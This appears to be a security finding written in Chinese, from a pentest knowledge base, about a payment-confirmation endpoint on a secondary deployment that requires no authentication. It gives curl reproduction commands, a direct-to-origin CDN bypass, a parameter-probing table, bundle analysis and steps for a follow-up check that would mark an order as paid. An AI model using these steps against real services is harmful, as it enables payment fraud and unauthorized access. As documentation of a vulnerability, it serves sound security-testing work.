# POST /api/pay/mock/{orderNo} 零鉴权：任意人可把任意订单置为已支付

## 0. 一句话
某业务站有**两套部署**：主站（走 CDN）与一套"第二部署"源站（裸 IP 明文 HTTP）。
第二部署上多出一条主站完全没有的 `POST /api/pay/mock/{orderNo}` ——
**零 Authorization / 零 Cookie** 即受理并进入订单查表分支，而同一后端其余 `/api/user/*` 一律 `401 未授權`。
前端支付结果页在 3 秒倒计时结束后自动调用它。⇒ 单条路由漏加鉴权 + 支付状态写入面。

## 1. 前置条件
- 第二部署源站 IP:PORT 公网可达（本例 `:8090`，同一后端 `:8091` 亦同）。
- 请求头 `Host: <业务域名>`（vhost 是 catch-all，但不带 Host 时语义可能落到别的站点，按授权范围对齐）。
- `curl --noproxy '*'` 直连（平台/本机代理会造成链路串台与响应改写，是本类目标第一假阴性来源）。
- 零账号、零凭据、零 Token、零 Cookie。

## 2. 复现

```bash
O='http://<BACKUP_IP>:8090'; VH='<MAIN_HOST>'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1'
C=(--noproxy '*' -sS -A "$UA" -H "Host: $VH")
```

### 2.1 基线：确认打的是应用本体，不是中间层兜底
```bash
curl "${C[@]}" -o /dev/null -w '%{http_code} %{size_download}\n' "$O/api/__nope_zz123"
# → 404  18     "404 page not found"（Go net/http 默认 404，逐字节可复现的指纹）
```

### 2.2 鉴权对照：同主机其它 C 端路由确实做鉴权前置
```bash
curl "${C[@]}" -o - -w '\n%{http_code} %{size_download}\n' "$O/api/user/profile"
# → 401  21     {"error":"未授權"}
```
再把 `/api/invite/code`、`/api/orders`、`/api/investments`、`/api/vip/plans`、
`/api/recharge-settings`、`/api/user/withdrawal-quota`、`/api/user/transfer-settings`（GET）与
`/api/feedback`（POST）各打一发，全部应同为 `401 / 21B`。
这一步是排他证据：**不是"整个服务全局放行"，只有 pay/mock 漏了**。

### 2.3 核心：零凭据进入订单查表
```bash
curl "${C[@]}" -D - -X POST "$O/api/pay/mock/999999999" \
  -H 'Content-Type: application/json' --data '{}'
```
```
HTTP/1.1 500 Internal Server Error
Content-Type: application/json; charset=utf-8
Content-Length: 28
X-Request-Id: <32位hex>
Access-Control-Allow-Origin: *

{"error":"record not found"}
```

### 2.4 参数层：证明是"真实查表"而非静态伪造响应
| 请求 | 响应 | 含义 |
|---|---|---|
| `POST /api/pay/mock/0` | 500 / 28B record not found | 数字 id 进入查表 |
| `POST /api/pay/mock/-1` | 500 / 28B | 负数未做类型校验 |
| `POST /api/pay/mock/abc` | 500 / 28B | **字符串未做严格类型校验即进持久层** |
| `POST /api/pay/mock/000000000000000000000000` | 500 / 28B | 超长 id 同分支 |
| `POST /api/pay/mock`（无 path 参数） | 404 / 18B | 路由确实需要 id 段 |
| `POST /api/pay/mock/0/`（尾斜杠） | 307 | 回落到带 id 路由 |
| `GET /api/pay/mock/0` | 404 / 18B | POST-only |

字符串/负数/超长 id 全部落到同一个 28B 错误体 ⇒ 参数被直接拼进持久层查询，是真实业务分支。

### 2.5 第二入口
```bash
curl "${C[@]}" -X POST "$O/api/pay/mock/0" -H 'Content-Type: application/json' --data '{}'
# 把 O 换成 :8091 端口 → 同 500 / 28B，逐字节一致
```

### 2.6 跨部署差分（本条的核心判据，必做）
```bash
# 经 CDN 边缘
curl -sS --noproxy '*' -o - -w '\n%{http_code} %{size_download}\n' \
  -X POST "https://<MAIN_HOST>/api/pay/mock/999999999" -H 'Content-Type: application/json' --data '{}'
# → 404  18

# 直连主站源站（绕过 CDN）
curl -sS --noproxy '*' --resolve "<MAIN_HOST>:443:<MAIN_ORIGIN_IP>" \
  -o - -w '\n%{http_code} %{size_download}\n' \
  -X POST "https://<MAIN_HOST>/api/pay/mock/999999999" -H 'Content-Type: application/json' --data '{}'
# → 404  18
```
两条通道都 404 ⇒ 主站代码里根本没注册这条路由，它是第二部署独有的增量暴露面。
前端 bundle 可做旁证：第二部署 `index-<hash>.js` 里 `pay/mock` 命中 1 次，主站 bundle 命中 0 次。

## 3. 前端语义（决定影响面，不是"调试入口"）
从第二部署的 JS bundle 原文可见支付结果页组件：
- 读 `useParams()` 的 `orderNo`，state 带 `amount` / `type`(如 `recharge`) / `returnTo`；
- `useEffect` 里起 3 秒倒计时 `[l,u]=useState(3)`，`l<=0` 时执行
  `await H.post('/pay/mock/' + orderNo)`，成功后 `i('支付成功','success')`。

⇒ `/pay/mock/:orderNo` 是**支付结果页在倒计时结束后自动调用的确认支付接口**，
零鉴权意味着任何知道/枚举到订单号的人都能替他人确认支付。

## 4. 影响与定级
- 已确证：双端口零凭据可达、确凿进入订单查表、与前端的支付成功状态机对接、主站不存在该路由。
- **未确证**：订单号生成规则与可枚举性未测；未对任何真实订单发请求，
  因此"能把某笔真实订单置为已支付"是按代码语义的推断 ⇒ 定 **high** 而非 critical。
- 放大面：`Access-Control-Allow-Origin: *` + 全程明文 HTTP ⇒ 任意第三方页面可在访客浏览器内跨域调用本路由并读回响应。

若后续拿到任一有效会话或订单号样本，可按此收口验证（注意涉及资金数据，需先获授权）：
带 token 自建一笔未支付单 → 去掉 Authorization 调 `/api/pay/mock/{orderNo}` → 查该单状态是否变为已支付。

## 5. 判据表
| 现象 | 结论 |
|---|---|
| `POST /api/pay/mock/{id}` 无凭据 → 500 / 28B `{"error":"record not found"}` + `X-Request-Id` | 进入业务层（应用级错误体），路由存在且零鉴权 |
| 同主机 `/api/user/*` → 401 / 21B `{"error":"未授權"}` | 排除"全局放行"，是单路由漏鉴权 |
| `0` / `-1` / `abc` / 超长串同响应 | 参数未类型校验，直达持久层 |
| 无 id → 404 / 18B，GET → 404 | 路由形态确认（POST + path 参数） |
| 主站同路径（CDN + 直连源站）均 404 / 18B | 第二部署独有暴露面 |
| 500 由统一网关对所有路径返回（其它路径也 500） | 此时不成立，属网关错误 |

## 6. 失败常见原因
1. 忘记带 `Host: <业务域名>` → 落到别的 vhost，回 404/其他站内容。
2. 走了代理 → 响应被改写/链路串台，拿不到 500/28B（必须 `--noproxy '*'`）。
3. 只测主站就下结论"路由不存在" → 必须做跨部署差分，第二部署是独立代码基。
4. 把主站 404 当"目标不存在" → 主站 404 恰恰是本条成立的必要对照。
5. 把 500 当"服务端崩了/无关" → 需看 body：应用级 JSON 错误体 + `X-Request-Id` 才说明进了业务。
6. 直接拿真实订单号验证"置为已支付" → 破坏性动作，须先取得授权与自建单。

## 7. 关联
- 同目标备用源站管理面暴露：`h5-ytyhtu-backup-origin-8091-admin-api-exposure`
- 同目标后台 API CORS 通配：`admin-json-api-cors-wildcard-preflight-authz-cleartext`

## 8. 检索词
pay/mock、mock payment、零鉴权支付确认、订单状态写入、第二部署、源站直连、跨部署差分、Go net/http 404 指纹、CORS 通配、明文 HTTP、业务逻辑越权、auth-validate control